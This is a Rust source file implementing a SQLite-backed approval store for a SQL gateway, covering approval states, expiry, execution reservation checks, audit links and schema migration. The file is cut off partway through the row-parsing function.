use std::path::{Path, PathBuf};
use std::time::Duration;

#[cfg(test)]
use std::sync::atomic::{AtomicUsize, Ordering};

use anyhow::{anyhow, bail, Context};
use chrono::{TimeDelta, Utc};
use rusqlite::{params, Connection, OpenFlags, OptionalExtension, Row};
use serde::{Deserialize, Serialize};
use serde_json::json;
use sha2::{Digest, Sha256};
use uuid::Uuid;

use crate::gate::types::{ActorType, RequestContext};
use crate::policy::loader::ApprovalPolicy;
use crate::policy::types::{Decision, DecisionClassification, DecisionExplain, RiskLevel};
use crate::session::types::PreparedStatementContext;

#[allow(
    dead_code,
    reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
)]
pub const DEFAULT_APPROVAL_TTL_SECONDS: i64 = 900;
pub const DEFAULT_APPROVAL_EXECUTING_STALE_SECONDS: i64 = 300;

#[cfg(test)]
static MIGRATION_WARN_EMISSIONS: AtomicUsize = AtomicUsize::new(0);
#[cfg(test)]
static MIGRATION_WARN_TWO_PENDING_EMISSIONS: AtomicUsize = AtomicUsize::new(0);

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct FullSqlUnavailableMigrationEntry {
    pub approval_id: String,
    pub previous_status: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct FullSqlUnavailableMigrationReport {
    pub expired: Vec<FullSqlUnavailableMigrationEntry>,
}

impl FullSqlUnavailableMigrationReport {
    pub fn affected_count(&self) -> usize {
        self.expired.len()
    }
}

#[derive(Debug, Serialize, Deserialize, Clone, Copy, PartialEq, Eq)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum ApprovalStatus {
    Pending,
    Approved,
    Rejected,
    Expired,
    Executing,
    Executed,
    ExecutionFailed,
    RequireManualReview,
}

impl ApprovalStatus {
    pub fn as_db(self) -> &'static str {
        match self {
            Self::Pending => "PENDING",
            Self::Approved => "APPROVED",
            Self::Rejected => "REJECTED",
            Self::Expired => "EXPIRED",
            Self::Executing => "EXECUTING",
            Self::Executed => "EXECUTED",
            Self::ExecutionFailed => "EXECUTION_FAILED",
            Self::RequireManualReview => "REQUIRE_MANUAL_REVIEW",
        }
    }

    fn from_db(value: &str) -> anyhow::Result<Self> {
        match value {
            "PENDING" => Ok(Self::Pending),
            "APPROVED" => Ok(Self::Approved),
            "REJECTED" => Ok(Self::Rejected),
            "EXPIRED" => Ok(Self::Expired),
            "EXECUTING" => Ok(Self::Executing),
            "EXECUTED" => Ok(Self::Executed),
            "EXECUTION_FAILED" => Ok(Self::ExecutionFailed),
            "REQUIRE_MANUAL_REVIEW" => Ok(Self::RequireManualReview),
            other => bail!("approval_store_corrupt: unknown approval status {other}"),
        }
    }

    #[allow(
        dead_code,
        reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
    )]
    pub fn is_resolved(self) -> bool {
        matches!(
            self,
            Self::Rejected
                | Self::Expired
                | Self::Executed
                | Self::ExecutionFailed
                | Self::RequireManualReview
        )
    }
}

#[derive(Debug, Serialize, Deserialize, Clone, Copy, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum ApprovalDecision {
    Approve,
    Reject,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct ApprovalRecord {
    pub approval_id: String,
    pub status: ApprovalStatus,

    pub request_id: String,
    #[serde(default)]
    pub request_hash: String,
    pub context: RequestContext,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub session_id: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub prepared_statement: Option<PreparedStatementContext>,

    pub actor: String,
    pub actor_type: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub app: Option<String>,
    pub tenant: String,
    pub env: String,

    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub raw_sql_redacted: Option<String>,
    #[serde(skip)]
    pub raw_sql: Option<String>,
    pub sql_fingerprint: String,
    pub classification: DecisionClassification,
    pub risk_level: RiskLevel,
    pub reason: String,
    pub reason_code: String,
    pub matched_rule: String,

    pub policy_id: Option<String>,
    pub policy_version: String,
    pub policy_sha256: Option<String>,

    pub approval: ApprovalPolicy,
    pub requested_at: String,
    pub created_at: String,
    pub expires_at: String,

    pub resolved_at: Option<String>,
    pub resolved_by: Option<String>,
    pub resolution_reason: Option<String>,
    pub resolution_comment: Option<String>,
    pub revealed_at: Option<String>,
    pub revealed_by: Option<String>,
    pub reveal_audit_event_id: Option<String>,

    pub execution_started_at: Option<String>,
    pub executed_at: Option<String>,
    pub execution_status: Option<String>,
    pub execution_audit_event_id: Option<String>,
    pub execution_failure_reason: Option<String>,

    pub created_audit_event_id: Option<String>,
    pub resolved_audit_event_id: Option<String>,
}

impl ApprovalRecord {
    pub fn original_explain(&self) -> DecisionExplain {
        let mut explain = DecisionExplain::new(
            Decision::RequireApproval,
            non_empty_or(&self.reason_code, "approval_required"),
            non_empty_or(&self.matched_rule, "approval.original_request"),
            self.policy_version.clone(),
            self.risk_level,
            non_empty_or(
                &self.reason,
                "Policy required explicit approval before execution.",
            ),
            self.classification.clone(),
        );
        explain.policy_id = self.policy_id.clone();
        explain.policy_sha256 = self.policy_sha256.clone();
        explain
    }
}

#[derive(Debug, Clone)]
pub struct ApprovalRetryProof<'a> {
    pub context: &'a RequestContext,
    pub policy_id: &'a str,
    pub policy_version: &'a str,
    pub policy_sha256: &'a str,
}

#[derive(Debug, Clone)]
pub struct ApprovalReservationError {
    pub reason: String,
    #[allow(
        dead_code,
        reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
    )]
    pub record: Option<ApprovalRecord>,
}

impl ApprovalReservationError {
    fn new(reason: impl Into<String>, record: Option<ApprovalRecord>) -> Self {
        Self {
            reason: reason.into(),
            record,
        }
    }
}

impl std::fmt::Display for ApprovalReservationError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}", self.reason)
    }
}

impl std::error::Error for ApprovalReservationError {}

#[derive(Debug)]
pub struct ApprovalStore {
    path: PathBuf,
    ttl_seconds: i64,
    executing_stale_seconds: i64,
    startup_migration: FullSqlUnavailableMigrationReport,
}

impl ApprovalStore {
    #[allow(
        dead_code,
        reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
    )]
    pub fn new(path: &Path) -> anyhow::Result<Self> {
        Self::with_options(
            path,
            DEFAULT_APPROVAL_TTL_SECONDS,
            DEFAULT_APPROVAL_EXECUTING_STALE_SECONDS,
        )
    }

    pub fn with_options(
        path: &Path,
        ttl_seconds: i64,
        executing_stale_seconds: i64,
    ) -> anyhow::Result<Self> {
        Self::with_options_internal(path, ttl_seconds, executing_stale_seconds, None)
    }

    pub fn with_options_and_audit(
        path: &Path,
        ttl_seconds: i64,
        executing_stale_seconds: i64,
        audit_logger: &crate::audit::logger::AuditLogger,
    ) -> anyhow::Result<Self> {
        Self::with_options_internal(
            path,
            ttl_seconds,
            executing_stale_seconds,
            Some(audit_logger),
        )
    }

    fn with_options_internal(
        path: &Path,
        ttl_seconds: i64,
        executing_stale_seconds: i64,
        audit_logger: Option<&crate::audit::logger::AuditLogger>,
    ) -> anyhow::Result<Self> {
        if ttl_seconds <= 0 {
            bail!("approval ttl must be positive");
        }
        if executing_stale_seconds <= 0 {
            bail!("approval executing stale seconds must be positive");
        }
        if let Some(parent) = path
            .parent()
            .filter(|parent| !parent.as_os_str().is_empty())
        {
            std::fs::create_dir_all(parent)?;
        }

        let mut store = Self {
            path: path.to_path_buf(),
            ttl_seconds,
            executing_stale_seconds,
            startup_migration: FullSqlUnavailableMigrationReport::default(),
        };
        let conn = store.open()?;
        store.startup_migration = initialize_schema(&conn, audit_logger)?;
        verify_schema(&conn)?;
        Ok(store)
    }

    pub fn startup_migration_report(&self) -> &FullSqlUnavailableMigrationReport {
        &self.startup_migration
    }

    #[allow(
        dead_code,
        reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
    )]
    pub fn path(&self) -> &Path {
        &self.path
    }

    pub fn ttl_seconds(&self) -> i64 {
        self.ttl_seconds
    }

    #[allow(
        dead_code,
        reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
    )]
    pub fn executing_stale_seconds(&self) -> i64 {
        self.executing_stale_seconds
    }

    pub fn new_approval_id() -> String {
        Uuid::new_v4().to_string()
    }

    #[allow(
        dead_code,
        reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
    )]
    pub fn create(
        &self,
        context: &RequestContext,
        explain: &DecisionExplain,
        approval: ApprovalPolicy,
    ) -> anyhow::Result<ApprovalRecord> {
        self.create_with_audit_id(Self::new_approval_id(), context, explain, approval, None)
    }

    pub fn create_with_audit_id(
        &self,
        approval_id: String,
        context: &RequestContext,
        explain: &DecisionExplain,
        approval: ApprovalPolicy,
        created_audit_event_id: Option<String>,
    ) -> anyhow::Result<ApprovalRecord> {
        let conn = self.open()?;
        let now = now_text();
        let expires_at = (Utc::now() + TimeDelta::seconds(self.ttl_seconds)).to_rfc3339();
        let context_for_store = redacted_context(context);
        let actor_type = actor_type_label(context.actor_type).to_string();
        let policy_id = explain
            .policy_id
            .clone()
            .and_then(non_empty_opt)
            .unwrap_or_else(|| "unknown".to_string());
        let policy_sha256 = explain
            .policy_sha256
            .clone()
            .and_then(non_empty_opt)
            .unwrap_or_else(|| "unknown".to_string());
        let request_hash = approval_request_hash(context, &explain.policy_version)?;
        let raw_sql_redacted = redact_sql(&context.sql);
        let classification_json = serde_json::to_string(&explain.classification)?;
        let context_json = serde_json::to_string(&context_for_store)?;
        let approval_json = serde_json::to_string(&approval)?;
        let prepared_statement_json = context
            .prepared_statement
            .as_ref()
            .map(serde_json::to_string)
            .transpose()?;

        conn.execute(
            "INSERT INTO approvals (
                approval_id, status, request_id, request_hash, actor, actor_type, app, tenant, env,
                raw_sql_redacted, raw_sql, sql_fingerprint, classification, risk_level, reason, matched_rule,
                policy_id, policy_version, policy_sha256, created_at, expires_at,
                created_audit_event_id, context_json, approval_json, session_id, prepared_statement_json
             ) VALUES (
                ?1, 'PENDING', ?2, ?3, ?4, ?5, ?6, ?7, ?8,
                ?9, ?10, ?11, ?12, ?13, ?14, ?15,
                ?16, ?17, ?18, ?19, ?20,
                ?21, ?22, ?23, ?24, ?25
             )",
            params![
                approval_id,
                context.request_id.to_string(),
                request_hash,
                context.actor,
                actor_type,
                context.app,
                context.tenant,
                context.env,
                raw_sql_redacted,
                context.sql,
                context.sql_fingerprint,
                classification_json,
                risk_label(explain.risk_level),
                explain.reason_code,
                explain.matched_rule,
                policy_id,
                explain.policy_version,
                policy_sha256,
                now,
                expires_at,
                created_audit_event_id,
                context_json,
                approval_json,
                context.session_id,
                prepared_statement_json,
            ],
        )?;

        self.get_required(&approval_id)
    }

    #[allow(
        dead_code,
        reason = "retained API is exercised by optional routes/tests or external evidence flows, not every Clippy target"
    )]
    pub fn resolve(
        &self,
        approval_id: &str,
        actor: &str,
        decision: ApprovalDecision,
        comment: Option<String>,
    ) -> anyhow::Result<ApprovalRecord> {
        self.resolve_with_audit(approval_id, actor, decision, comment, |_, _, _, _| Ok(None))
    }

    pub fn resolve_with_audit<F>(
        &self,
        approval_id: &str,
        actor: &str,
        decision: ApprovalDecision,
        comment: Option<String>,
        audit: F,
    ) -> anyhow::Result<ApprovalRecord>
    where
        F: FnOnce(
            &ApprovalRecord,
            bool,
            &DecisionExplain,
            &DecisionExplain,
        ) -> anyhow::Result<Option<String>>,
    {
        let mut conn = self.open()?;
        expire_due(&conn)?;
        let tx = conn.transaction()?;
        let Some(existing) = select_record_tx(&tx, approval_id)? else {
            bail!("approval_id not found");
        };

        if existing.status == ApprovalStatus::Expired || expired(&existing) {
            tx.execute(
                "UPDATE approvals SET status = 'EXPIRED' WHERE approval_id = ?1 AND status IN ('PENDING', 'APPROVED')",
                params![approval_id],
            )?;
            tx.commit()?;
            bail!("approval_expired");
        }

        if existing.status != ApprovalStatus::Pending {
            bail!("approval_id is already resolved");
        }

        if !existing.request_hash.is_empty() {
            let expected_hash = approval_request_hash(&existing.context, &existing.policy_version)?;
            if existing.request_hash != expected_hash {
                bail!("approval request_hash mismatch");
            }
        }

        let approved = decision == ApprovalDecision::Approve;
        let status = if approved {
            ApprovalStatus::Approved
        } else {
            ApprovalStatus::Rejected
        };
        let resolution_reason = if approved {
            "approval_granted"
        } else {
            "approval_rejected"
        };
        let resolved_at = now_text();
        let mut record = existing.clone();
        record.status = status;
        record.resolved_at = Some(resolved_at.clone());
        record.resolved_by = Some(actor.to_string());
        record.resolution_reason = Some(resolution_reason.to_string());
        record.resolution_comment = comment.clone();

        let original_explain = existing.original_explain();
        let resolution_explain =
            resolution_explain_for_record(&record, approved, resolution_reason, &original_explain);
        let audit_event_id = audit(&record, approved, &resolution_explain, &original_explain)?;

        let rows = tx.execute(
            "UPDATE approvals
             SET status = ?1,
                 resolved_at = ?2,
                 resolved_by = ?3,
                 resolution_reason = ?4,
                 resolved_audit_event_id = ?5
             WHERE approval_id = ?6
               AND status = 'PENDING'",
            params![
                status.as_db(),
                resolved_at,
                actor,
                comment.or_else(|| Some(resolution_reason.to_string())),
                audit_event_id,
                approval_id,
            ],
        )?;

        if rows != 1 {
            bail!("approval_id is already resolved");
        }

        tx.commit()?;
        self.get_required(approval_id)
    }

    pub fn mark_sql_revealed(
        &self,
        approval_id: &str,
        revealed_by: &str,
        audit_event_id: &str,
    ) -> anyhow::Result<ApprovalRecord> {
        let conn = self.open()?;
        let revealed_at = now_text();
        let rows = conn.execute(
            "UPDATE approvals
             SET revealed_at = ?1,
                 revealed_by = ?2,
                 reveal_audit_event_id = ?3
             WHERE approval_id = ?4
               AND raw_sql IS NOT NULL",
            params![revealed_at, revealed_by, audit_event_id, approval_id],
        )?;
        if rows != 1 {
            bail!("full_sql_unavailable");
        }
        self.get_required(approval_id)
    }

    #[expect(
        clippy::result_large_err,
        reason = "existing API returns structured failure context; boxing/refactor deferred to avoid changing error semantics during Round 6"
    )]
    pub fn reserve_for_execution(
        &self,
        approval_id: &str,
        proof: ApprovalRetryProof<'_>,
    ) -> Result<ApprovalRecord, ApprovalReservationError> {
        let mut conn = self
            .open()
            .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?;
        expire_due(&conn)
            .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?;
        let tx = conn
            .transaction()
            .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?;
        let now = now_text();
        let actor_type = actor_type_label(proof.context.actor_type);
        let classification_json = serde_json::to_string(&proof.context.classification_summary())
            .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?;

        let rows = tx
            .execute(
                "UPDATE approvals
                 SET status = 'EXECUTING',
                     execution_started_at = ?1,
                     execution_status = 'EXECUTING'
                 WHERE approval_id = ?2
                   AND status = 'APPROVED'
                   AND executed_at IS NULL
                   AND expires_at > ?3
                   AND sql_fingerprint = ?4
                   AND actor = ?5
                   AND actor_type = ?6
                   AND tenant = ?7
                   AND env = ?8
                   AND COALESCE(app, '') = ?9
                   AND policy_id = ?10
                   AND policy_version = ?11
                   AND policy_sha256 = ?12
                   AND classification = ?13
                   AND raw_sql = ?14",
                params![
                    now,
                    approval_id,
                    now,
                    proof.context.sql_fingerprint,
                    proof.context.actor,
                    actor_type,
                    proof.context.tenant,
                    proof.context.env,
                    proof.context.app,
                    proof.policy_id,
                    proof.policy_version,
                    proof.policy_sha256,
                    classification_json,
                    proof.context.sql,
                ],
            )
            .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?;

        if rows == 1 {
            let record = select_record_tx(&tx, approval_id)
                .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?
                .ok_or_else(|| ApprovalReservationError::new("approval_not_found", None))?;
            tx.commit()
                .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?;
            return Ok(record);
        }

        let record = select_record_tx(&tx, approval_id)
            .map_err(|error| ApprovalReservationError::new(error.to_string(), None))?;
        let reason = reservation_block_reason(record.as_ref(), &proof, &classification_json);
        tx.commit()
            .map_err(|error| ApprovalReservationError::new(error.to_string(), record.clone()))?;
        Err(ApprovalReservationError::new(reason, record))
    }

    pub fn mark_executed(
        &self,
        approval_id: &str,
        execution_audit_event_id: &str,
    ) -> anyhow::Result<ApprovalRecord> {
        let conn = self.open()?;
        let now = now_text();
        let rows = conn.execute(
            "UPDATE approvals
             SET status = 'EXECUTED',
                 executed_at = ?1,
                 execution_status = 'EXECUTED',
                 execution_audit_event_id = ?2
             WHERE approval_id = ?3
               AND status = 'EXECUTING'
               AND executed_at IS NULL",
            params![now, execution_audit_event_id, approval_id],
        )?;
        if rows != 1 {
            bail!("approval_execution_state_conflict");
        }
        self.get_required(approval_id)
    }

    pub fn mark_execution_failed(
        &self,
        approval_id: &str,
        failure_reason: &str,
        execution_audit_event_id: Option<&str>,
    ) -> anyhow::Result<ApprovalRecord> {
        let conn = self.open()?;
        let rows = conn.execute(
            "UPDATE approvals
             SET status = 'EXECUTION_FAILED',
                 execution_status = 'EXECUTION_FAILED',
                 execution_failure_reason = ?1,
                 execution_audit_event_id = COALESCE(?2, execution_audit_event_id)
             WHERE approval_id = ?3
               AND status = 'EXECUTING'",
            params![failure_reason, execution_audit_event_id, approval_id],
        )?;
        if rows != 1 {
            bail!("approval_execution_state_conflict");
        }
        self.get_required(approval_id)
    }

    pub fn mark_requires_manual_review(
        &self,
        approval_id: &str,
        failure_reason: &str,
        execution_audit_event_id: Option<&str>,
    ) -> anyhow::Result<ApprovalRecord> {
        let conn = self.open()?;
        let rows = conn.execute(
            "UPDATE approvals
             SET status = 'REQUIRE_MANUAL_REVIEW',
                 execution_status = 'REQUIRE_MANUAL_REVIEW',
                 execution_failure_reason = ?1,
                 execution_audit_event_id = COALESCE(?2, execution_audit_event_id)
             WHERE approval_id = ?3
               AND status = 'EXECUTING'",
            params![failure_reason, execution_audit_event_id, approval_id],
        )?;
        if rows != 1 {
            bail!("approval_execution_state_conflict");
        }
        self.get_required(approval_id)
    }

    pub fn recover_stale_executing(&self) -> anyhow::Result<Vec<ApprovalRecord>> {
        let conn = self.open()?;
        let cutoff = (Utc::now() - TimeDelta::seconds(self.executing_stale_seconds)).to_rfc3339();
        let mut stmt = conn.prepare(
            "SELECT * FROM approvals
             WHERE status = 'EXECUTING'
               AND execution_started_at IS NOT NULL
               AND execution_started_at <= ?1",
        )?;
        let stale = stmt
            .query_map(params![cutoff], row_to_record)?
            .collect::<Result<Vec<_>, _>>()?;
        drop(stmt);

        for record in &stale {
            conn.execute(
                "UPDATE approvals
                 SET status = 'EXECUTION_FAILED',
                     execution_status = 'EXECUTION_FAILED',
                     execution_failure_reason = 'stale_execution_detected_on_startup'
                 WHERE approval_id = ?1
                   AND status = 'EXECUTING'",
                params![record.approval_id],
            )?;
        }

        stale
            .into_iter()
            .map(|record| self.get_required(&record.approval_id))
            .collect()
    }

    pub fn get(&self, approval_id: &str) -> anyhow::Result<Option<ApprovalRecord>> {
        let conn = self.open()?;
        let record = conn
            .query_row(
                "SELECT * FROM approvals WHERE approval_id = ?1",
                params![approval_id],
                row_to_record,
            )
            .optional()?;
        Ok(record)
    }

    pub fn list(&self) -> Vec<ApprovalRecord> {
        match self.list_result() {
            Ok(records) => records,
            Err(error) => {
                tracing::error!(error = %error, "approval SQLite list failed");
                Vec::new()
            }
        }
    }

    pub fn list_result(&self) -> anyhow::Result<Vec<ApprovalRecord>> {
        let conn = self.open()?;
        expire_due(&conn)?;
        let mut stmt = conn.prepare("SELECT * FROM approvals ORDER BY created_at DESC")?;
        let records = stmt
            .query_map([], row_to_record)?
            .collect::<Result<Vec<_>, _>>()?;
        Ok(records)
    }

    #[allow(
        dead_code,
        reason = "read-only approval export remains available to standalone evidence tooling and cannot mutate approval state"
    )]
    pub fn list_readonly_result(&self) -> anyhow::Result<Vec<ApprovalRecord>> {
        let conn = self.open()?;
        let mut stmt = conn.prepare("SELECT * FROM approvals ORDER BY created_at ASC")?;
        let records = stmt
            .query_map([], row_to_record)?
            .collect::<Result<Vec<_>, _>>()?;
        Ok(records)
    }

    #[allow(
        dead_code,
        reason = "read-only approval export remains available to standalone evidence tooling and fails when the store is absent"
    )]
    pub fn list_existing_readonly(path: &Path) -> anyhow::Result<Vec<ApprovalRecord>> {
        if !path.exists() {
            bail!("approval_store_unreadable: approval SQLite DB does not exist");
        }
        let metadata = std::fs::metadata(path)
            .with_context(|| format!("failed to stat approval SQLite DB {}", path.display()))?;
        if metadata.len() == 0 {
            bail!("approval_store_unreadable: approval SQLite DB is empty");
        }
        let conn = Connection::open_with_flags(path, OpenFlags::SQLITE_OPEN_READ_ONLY)
            .with_context(|| format!("failed to open approval SQLite DB {}", path.display()))?;
        configure_readonly_connection(&conn)?;
        verify_sqlite_file_size(path, &conn)?;
        verify_schema(&conn)?;
        let mut stmt = conn.prepare("SELECT * FROM approvals ORDER BY created_at ASC")?;
        let records = stmt
            .query_map([], row_to_record)?
            .collect::<Result<Vec<_>, _>>()?;
        Ok(records)
    }

    fn get_required(&self, approval_id: &str) -> anyhow::Result<ApprovalRecord> {
        self.get(approval_id)?
            .ok_or_else(|| anyhow!("approval_id not found"))
    }

    fn open(&self) -> anyhow::Result<Connection> {
        let conn = Connection::open(&self.path).with_context(|| {
            format!("failed to open approval SQLite DB {}", self.path.display())
        })?;
        configure_connection(&conn)?;
        verify_sqlite_file_size(&self.path, &conn)?;
        Ok(conn)
    }
}

fn configure_connection(conn: &Connection) -> anyhow::Result<()> {
    conn.busy_timeout(Duration::from_millis(5000))?;
    conn.execute_batch(
        "PRAGMA journal_mode = WAL;
         PRAGMA synchronous = FULL;
         PRAGMA foreign_keys = ON;
         PRAGMA busy_timeout = 5000;",
    )?;
    let integrity: String = conn.query_row("PRAGMA integrity_check", [], |row| row.get(0))?;
    if integrity != "ok" {
        bail!("approval_store_corrupt: SQLite integrity_check failed: {integrity}");
    }
    Ok(())
}

#[allow(
    dead_code,
    reason = "shared read-only connection hardening is retained for standalone export tooling and grants no write capability"
)]
fn configure_readonly_connection(conn: &Connection) -> anyhow::Result<()> {
    conn.busy_timeout(Duration::from_millis(5000))?;
    conn.execute_batch(
        "PRAGMA foreign_keys = ON;
         PRAGMA busy_timeout = 5000;",
    )?;
    let integrity: String = conn.query_row("PRAGMA integrity_check", [], |row| row.get(0))?;
    if integrity != "ok" {
        bail!("approval_store_corrupt: SQLite integrity_check failed: {integrity}");
    }
    Ok(())
}

fn verify_sqlite_file_size(path: &Path, conn: &Connection) -> anyhow::Result<()> {
    let len = std::fs::metadata(path)
        .with_context(|| format!("failed to stat approval SQLite DB {}", path.display()))?
        .len();
    if len == 0 {
        return Ok(());
    }
    let page_size = conn.query_row("PRAGMA page_size", [], |row| row.get::<_, i64>(0))? as u64;
    if page_size > 0 && len % page_size != 0 {
        bail!("approval_store_corrupt: SQLite file size is not aligned to page size");
    }
    Ok(())
}

fn initialize_schema(
    conn: &Connection,
    audit_logger: Option<&crate::audit::logger::AuditLogger>,
) -> anyhow::Result<FullSqlUnavailableMigrationReport> {
    conn.execute_batch(
        "CREATE TABLE IF NOT EXISTS approvals (
            approval_id TEXT PRIMARY KEY,
            status TEXT NOT NULL CHECK (status IN (
                'PENDING',
                'APPROVED',
                'REJECTED',
                'EXPIRED',
                'EXECUTING',
                'EXECUTED',
                'EXECUTION_FAILED',
                'REQUIRE_MANUAL_REVIEW'
            )),

            actor TEXT NOT NULL,
            actor_type TEXT NOT NULL,
            app TEXT,
            tenant TEXT NOT NULL,
            env TEXT NOT NULL,

            raw_sql_redacted TEXT,
            raw_sql TEXT,
            sql_fingerprint TEXT NOT NULL,
            classification TEXT NOT NULL,
            risk_level TEXT NOT NULL,
            reason TEXT NOT NULL,
            matched_rule TEXT NOT NULL,

            policy_id TEXT NOT NULL,
            policy_version TEXT NOT NULL,
            policy_sha256 TEXT NOT NULL,

            created_at TEXT NOT NULL,
            expires_at TEXT NOT NULL,

            resolved_at TEXT,
            resolved_by TEXT,
            resolution_reason TEXT,

            revealed_at TEXT,
            revealed_by TEXT,
            reveal_audit_event_id TEXT,

            execution_started_at TEXT,
            executed_at TEXT,
            execution_status TEXT,
            execution_audit_event_id TEXT,
            execution_failure_reason TEXT,

            created_audit_event_id TEXT,
            resolved_audit_event_id TEXT,

            request_id TEXT NOT NULL,
            request_hash TEXT NOT NULL,
            context_json TEXT NOT NULL,
            approval_json TEXT NOT NULL,
            session_id TEXT,
            prepared_statement_json TEXT
        );

        CREATE INDEX IF NOT EXISTS idx_approvals_status ON approvals(status);
        CREATE INDEX IF NOT EXISTS idx_approvals_expires_at ON approvals(expires_at);
        CREATE INDEX IF NOT EXISTS idx_approvals_sql_fingerprint ON approvals(sql_fingerprint);
        CREATE INDEX IF NOT EXISTS idx_approvals_actor ON approvals(actor);
        CREATE INDEX IF NOT EXISTS idx_approvals_tenant ON approvals(tenant);
        CREATE INDEX IF NOT EXISTS idx_approvals_env ON approvals(env);
        CREATE INDEX IF NOT EXISTS idx_approvals_policy_sha256 ON approvals(policy_sha256);",
    )?;
    if !schema_has_column(conn, "raw_sql")? {
        conn.execute("ALTER TABLE approvals ADD COLUMN raw_sql TEXT", [])?;
    }
    if !schema_has_column(conn, "revealed_at")? {
        conn.execute("ALTER TABLE approvals ADD COLUMN revealed_at TEXT", [])?;
    }
    if !schema_has_column(conn, "revealed_by")? {
        conn.execute("ALTER TABLE approvals ADD COLUMN revealed_by TEXT", [])?;
    }
    if !schema_has_column(conn, "reveal_audit_event_id")? {
        conn.execute(
            "ALTER TABLE approvals ADD COLUMN reveal_audit_event_id TEXT",
            [],
        )?;
    }
    let expired = {
        let mut stmt = conn.prepare(
            "SELECT approval_id, status
             FROM approvals
             WHERE status IN ('PENDING', 'APPROVED')
               AND raw_sql IS NULL
             ORDER BY approval_id",
        )?;
        let entries = stmt
            .query_map([], |row| {
                Ok(FullSqlUnavailableMigrationEntry {
                    approval_id: row.get(0)?,
                    previous_status: row.get(1)?,
                })
            })?
            .collect::<Result<Vec<_>, _>>()?;
        entries
    };
    let pending_count = expired
        .iter()
        .filter(|entry| entry.previous_status == "PENDING")
        .count();
    let approved_count = expired
        .iter()
        .filter(|entry| entry.previous_status == "APPROVED")
        .count();
    emit_full_sql_migration_warning(expired.len(), pending_count, approved_count, &expired);
    if !expired.is_empty() {
        if let Some(audit_logger) = audit_logger {
            audit_logger
                .log(crate::audit::logger::approval_expired_full_sql_unavailable_event(&expired))?;
        }
    }

    let affected = conn.execute(
        "UPDATE approvals
         SET status = 'EXPIRED',
             resolution_reason = 'full_sql_unavailable'
         WHERE status IN ('PENDING', 'APPROVED')
           AND raw_sql IS NULL",
        [],
    )?;
    if affected != expired.len() {
        bail!(
            "approval_store_corrupt: full-SQL migration selected {} row(s) but expired {affected}",
            expired.len()
        );
    }
    Ok(FullSqlUnavailableMigrationReport { expired })
}

fn emit_full_sql_migration_warning(
    affected_count: usize,
    pending_count: usize,
    approved_count: usize,
    expired: &[FullSqlUnavailableMigrationEntry],
) {
    #[cfg(test)]
    {
        if affected_count == 2 && pending_count == 2 && approved_count == 0 {
            MIGRATION_WARN_TWO_PENDING_EMISSIONS.fetch_add(1, Ordering::SeqCst);
        }
        MIGRATION_WARN_EMISSIONS.fetch_add(1, Ordering::SeqCst);
    }
    tracing::warn!(
        affected_count,
        pending_count,
        approved_count,
        approval_ids = ?expired.iter().map(|entry| &entry.approval_id).collect::<Vec<_>>(),
        "approval migration checked for records whose exact SQL is unavailable"
    );
}

fn schema_has_column(conn: &Connection, expected: &str) -> anyhow::Result<bool> {
    let mut stmt = conn.prepare("PRAGMA table_info(approvals)")?;
    let columns = stmt
        .query_map([], |row| row.get::<_, String>(1))?
        .collect::<Result<Vec<_>, _>>()?;
    Ok(columns.iter().any(|column| column == expected))
}

fn verify_schema(conn: &Connection) -> anyhow::Result<()> {
    let required = [
        "approval_id",
        "status",
        "actor",
        "actor_type",
        "app",
        "tenant",
        "env",
        "raw_sql_redacted",
        "raw_sql",
        "sql_fingerprint",
        "classification",
        "risk_level",
        "reason",
        "matched_rule",
        "policy_id",
        "policy_version",
        "policy_sha256",
        "created_at",
        "expires_at",
        "resolved_at",
        "resolved_by",
        "resolution_reason",
        "revealed_at",
        "revealed_by",
        "reveal_audit_event_id",
        "execution_started_at",
        "executed_at",
        "execution_status",
        "execution_audit_event_id",
        "execution_failure_reason",
        "created_audit_event_id",
        "resolved_audit_event_id",
    ];
    let mut stmt = conn.prepare("PRAGMA table_info(approvals)")?;
    let columns = stmt
        .query_map([], |row| row.get::<_, String>(1))?
        .collect::<Result<Vec<_>, _>>()?;
    for column in required {
        if !columns.iter().any(|existing| existing == column) {
            bail!("approval_store_corrupt: required column missing: {column}");
        }
    }
    Ok(())
}

fn expire_due(conn: &Connection) -> anyhow::Result<usize> {
    let now = now_text();
    let rows = conn.execute(
        "UPDATE approvals
         SET status = 'EXPIRED'
         WHERE status IN ('PENDING', 'APPROVED')
           AND expires_at <= ?1",
        params![now],
    )?;
    Ok(rows)
}

fn select_record_tx(
    tx: &rusqlite::Transaction<'_>,
    approval_id: &str,
) -> anyhow::Result<Option<ApprovalRecord>> {
    Ok(tx
        .query_row(
            "SELECT * FROM approvals WHERE approval_id = ?1",
            params![approval_id],
            row_to_record,
        )
        .optional()?)
}

fn row_to_record(row: &Row<'_>) -> rusqlite::Result<ApprovalRecord> {
    let status_raw: String = row.get("status")?;
    let context_json: String = row.get("context_json")?;
    let approval_json: String = row.get("approval_json")?;
    let classification_json: String = row.get("classification")?;
    let risk_level_raw: String = row.get("risk_level")?;
    let reason: String = row.get("reason")?;
    let created_at: String = row.get("created_at")?;

    let context: RequestContext = serde_json::from_str(&context_json).map_err(serde_to_sql)?;
